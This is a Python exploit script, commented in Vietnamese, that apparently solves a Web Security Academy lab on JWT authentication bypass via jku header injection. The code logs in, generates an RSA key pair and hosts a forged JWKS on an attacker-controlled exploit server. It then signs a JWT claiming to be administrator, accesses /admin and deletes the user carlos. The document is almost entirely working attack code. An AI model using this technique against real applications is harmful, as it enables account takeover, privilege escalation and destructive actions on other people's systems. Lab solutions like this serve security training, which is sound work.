# python jwt_attacks_solution_5.py -t https://0ac4007a03d7c005820993c90098008d.web-security-academy.net/ -u wiener -p peter -es https://exploit-0a9f00120324c04d821f9207010a00a2.exploit-server.net/ --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import base64
import json
import time

from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.backends import default_backend


class JWTAttackExploit:
    def __init__(self, target_url, username, password, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password

        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        # Khóa RSA sinh một lần cho cả phiên
        self.private_key = rsa.generate_private_key(
            public_exponent=65537,
            key_size=2048,
            backend=default_backend()
        )
        self.public_numbers = self.private_key.public_key().public_numbers()

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def extract_csrf_token(self, html_text):
        match = re.findall(r'(?<=name="csrf"\svalue=")[^"]+', html_text)
        return match[0] if match else None

    @staticmethod
    def b64url_decode(data: str) -> bytes:
        """Base64url decode có padding."""
        padding = '=' * (-len(data) % 4)
        return base64.urlsafe_b64decode(data + padding)

    @staticmethod
    def b64url_encode(data: bytes) -> str:
        """Base64url encode không padding (đúng chuẩn JWT)."""
        return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

    @staticmethod
    def int_to_b64url(n: int) -> str:
        """Chuyển số nguyên lớn sang base64url big-endian, không padding."""
        length = (n.bit_length() + 7) // 8
        return JWTAttackExploit.b64url_encode(n.to_bytes(length, 'big'))

    def build_jwks(self, kid: str) -> dict:
        """Dựng JWKS chỉ chứa public key (kty, e, kid, n)."""
        return {
            "keys": [
                {
                    "kty": "RSA",
                    "e": self.int_to_b64url(self.public_numbers.e),
                    "kid": kid,
                    "n": self.int_to_b64url(self.public_numbers.n)
                }
            ]
        }

    def host_jwks(self, exploit_server: str, path: str, jwks: dict) -> str:
        """POST JWKS lên exploit server, trả về URL công khai."""
        exploit_url = exploit_server.rstrip('/')
        body = json.dumps(jwks)
        data = {
            "urlIsHttps": "on",
            "responseFile": path,
            "responseHead": "HTTP/1.1 200 OK\r\nContent-Type: application/json; charset=utf-8",
            "responseBody": body,
            "formAction": "STORE"
        }
        res = self.session.post(exploit_url + "/", data=data, follow_redirects=False)
        if res.status_code != 200:
            raise RuntimeError(f"Host JWKS thất bại: {res.status_code}")
        return f"{exploit_url}{path}"

    def decode_jwt(self, token: str):
        """Tách JWT thành (header_dict, payload_dict, signature_str)."""
        header_b64, payload_b64, signature = token.split('.')
        header = json.loads(self.b64url_decode(header_b64))
        payload = json.loads(self.b64url_decode(payload_b64))
        return header, payload, signature

    def sign_rs256(self, header: dict, payload: dict) -> str:
        """Ký JWT bằng RS256 với private key của ta."""
        header_b64 = self.b64url_encode(json.dumps(header, separators=(',', ':')).encode())
        payload_b64 = self.b64url_encode(json.dumps(payload, separators=(',', ':')).encode())
        signing_input = f"{header_b64}.{payload_b64}".encode()
        sig = self.private_key.sign(
            signing_input,
            padding.PKCS1v15(),
            hashes.SHA256()
        )
        return f"{header_b64}.{payload_b64}.{self.b64url_encode(sig)}"

    def verify_rs256(self, token: str) -> bool:
        """Verify lại token vừa ký bằng public key của ta (self-check)."""
        h, p, s = token.split('.')
        signing_input = f"{h}.{p}".encode()
        try:
            self.private_key.public_key().verify(
                self.b64url_decode(s),
                signing_input,
                padding.PKCS1v15(),
                hashes.SHA256()
            )
            return True
        except Exception:
            return False

    def login(self, username, password, follow_redirects=False):
        login_url = f"{self.url}/login"
        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)

        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }

        res = self.session.post(login_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /login → {res.status_code}")
        return res

    def get_session_jwt(self) -> str:
        """Lấy JWT từ cookie session sau khi login."""
        token = self.session.cookies.get("session")
        if not token:
            raise RuntimeError("Không tìm thấy cookie 'session' sau khi login")
        return token

    def check_solved(self, follow_redirects=True):
        res = self.session.get(f"{self.url}/", follow_redirects=follow_redirects)
        return "Congratulations, you solved the lab!" in res.text

    def get_admin_panel(self, token: str):
        """Gửi request /admin với JWT tùy chỉnh."""
        res = self.session.get(
            f"{self.url}/admin",
            headers={"Cookie": f"session={token}"},
            follow_redirects=False
        )
        return res

    def delete_user(self, token: str, username: str):
        """Gọi endpoint xóa user."""
        res = self.session.get(
            f"{self.url}/admin/delete?username={username}",
            headers={"Cookie": f"session={token}"},
            follow_redirects=False
        )
        return res


def main():
    parser = argparse.ArgumentParser(description="Lab: JWT authentication bypass via jku header injection")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("-es", "--exploit-server", required=True, help="Exploit server URL (e.g. https://exploit-xxx.exploit-server.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit_bot = JWTAttackExploit(
        args.target,
        args.username,
        args.password,
        args.proxy
    )

    # STEP 1: Login
    print("\n[*] STEP 1: Login")
    res = exploit_bot.login(exploit_bot.username, exploit_bot.password)
    if res.status_code != 302:
        print(f"[-] Login failed: {res.status_code}")
        return

    # STEP 2: Lấy & decode JWT
    print("\n[*] STEP 2: Decode JWT")
    original_token = exploit_bot.get_session_jwt()
    header, payload, signature = exploit_bot.decode_jwt(original_token)
    print(f"Header : {header}")
    print(f"Payload: {payload}")
    print(f"Sig    : {signature}")

    # STEP 3: Host JWKS lên exploit server
    print("\n[*] STEP 3: Host JWKS lên exploit server")
    kid = header.get("kid", "attacker-key")
    jwks = exploit_bot.build_jwks(kid)
    jku_url = exploit_bot.host_jwks(args.exploit_server, "/exploit", jwks)
    print(f"[+] JWKS hosted: {jku_url}")
    print(f"[+] kid         : {kid}")

    # STEP 4: Dựng JWT giả - thêm jku vào header, đổi sub, ký RS256
    print("\n[*] STEP 4: Dựng JWT với jku injection + sub='administrator'")
    forged_header = {
        "kid": kid,
        "alg": "RS256",
        "jku": jku_url
    }
    forged_payload = dict(payload)
    forged_payload["sub"] = "administrator"

    forged_token = exploit_bot.sign_rs256(forged_header, forged_payload)

    if not exploit_bot.verify_rs256(forged_token):
        print("[-] Tự verify thất bại - lỗi ký.")
        return
    print(f"[+] Token đã ký & verify OK: {forged_token[:100]}...")

    # STEP 5: Verify bypass admin panel
    print("\n[*] STEP 5: Verify bypass /admin")
    res = exploit_bot.get_admin_panel(forged_token)
    print(f"GET /admin → {res.status_code}")
    if res.status_code != 200:
        print("[-] Bypass thất bại, dừng.")
        return
    print("[+] Bypass thành công, có quyền admin panel.")

    # STEP 6: Xóa carlos + check solved
    print("\n[*] STEP 6: Xóa user 'carlos'")
    res = exploit_bot.delete_user(forged_token, "carlos")
    print(f"GET /admin/delete?username=carlos → {res.status_code}")

    print("\n[*] STEP 7: Kiểm tra trạng thái lab")
    time.sleep(1)
    if exploit_bot.check_solved():
        print("[+] Solved lab!")
    else:
        print("[-] Chưa solved, kiểm tra lại.")


if __name__ == "__main__":
    main()